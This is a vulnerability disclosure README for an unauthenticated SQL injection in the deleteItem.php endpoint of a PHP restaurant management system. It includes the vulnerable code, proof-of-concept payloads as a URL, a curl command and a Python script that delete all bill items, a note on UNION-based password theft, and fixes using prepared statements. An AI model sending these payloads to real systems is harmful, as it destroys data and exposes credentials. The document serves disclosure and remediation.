# Unauthenticated Remote SQL Injection in Restaurant App

![SQLi_CVE_Report screenshot](docs/screenshot.png)

## Overview
This repository contains the technical analysis and Proof of Concept (PoC) for a critical vulnerability discovered in the **Restaurant Management System** (`BryanTheLai/RestaurantProject`). The vulnerability allows an unauthenticated remote attacker to execute arbitrary SQL commands against the backend database, leading to complete data loss or unauthorized information disclosure.

## Vulnerability Details
- **Vulnerability Type:** SQL Injection (CWE-89) & Missing Authentication for Critical Function (CWE-306)
- **Affected Component:** `/adminSide/posBackend/deleteItem.php`
- **CVSS v3.1 Score:** 9.8 (Critical)
- **CVSS Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`
- **Discoverer:** [Shubham Bhasker](https://github.com/0xDracarys/)

## Technical Analysis

### 1. The Vulnerability
The application fails to implement session validation on administrative backend scripts. Furthermore, user-supplied input from the `bill_item_id` GET parameter is directly concatenated into a SQL `DELETE` statement.

### 2. Vulnerable Code Snippet
In `adminSide/posBackend/deleteItem.php`:
```php
$bill_item_id = $_GET['bill_item_id']; // Source: Untrusted User Input
// Sink: Direct concatenation into SQL query
$delete_query = "DELETE FROM bill_items WHERE bill_item_id = '$bill_item_id'";
if (mysqli_query($link, $delete_query)) { 
    // ... execution continues
}
```

## Proof of Concept (PoC)

### Method 1: Manual Browser Exploit
Navigate to the following URL in an Incognito window (no login required):
```text
http://[TARGET_IP]/adminSide/posBackend/deleteItem.php?bill_item_id=1' OR '1'='1&table_id=1&item_id=MD1&bill_id=1
```
**Effect:** Deletes all records from the `bill_items` table.

### Method 2: cURL
```bash
curl -i "http://[TARGET_IP]/adminSide/posBackend/deleteItem.php?bill_item_id=1%27%20OR%20%271%27=%271&table_id=1&item_id=MD1&bill_id=1"
```

### Method 3: Python Automation
```python
import requests

target = "http://localhost/RestaurantProject"
endpoint = "/adminSide/posBackend/deleteItem.php"
payload = "1' OR '1'='1"

params = {
    'bill_item_id': payload,
    'table_id': '1',
    'item_id': 'MD1',
    'bill_id': '1'
}

response = requests.get(target + endpoint, params=params, allow_redirects=False)

if response.status_code == 302:
    print("[+] Exploit Successful: Unauthenticated SQL Injection confirmed.")
```

---

## Impact
An attacker can:
- **Wipe Databases:** Delete all active restaurant orders and historical data.
- **Exfiltrate Data:** Use `UNION` based injection to read the `Accounts` table, exposing plain-text passwords.
- **Bypass Security:** Perform administrative actions without any valid credentials.

---

## Mitigation & Remediation

### 1. Authentication Guard
Add a session check to the top of every administrative file:
```php
session_start();
if (!isset($_SESSION['logged_account_id'])) {
    header("Location: ../StaffLogin/login.php");
    exit();
}
```

### 2. Prepared Statements
Use parameterized queries to prevent SQL injection:
```php
$stmt = $link->prepare("DELETE FROM bill_items WHERE bill_item_id = ?");
$stmt->bind_param("s", $_GET['bill_item_id']);
$stmt->execute();
$stmt->close();
```

---

## Disclaimer
This research is for educational and ethical security testing purposes only. The vulnerability has been reported to the maintainer for remediation. Unauthorized access to computer systems is illegal.
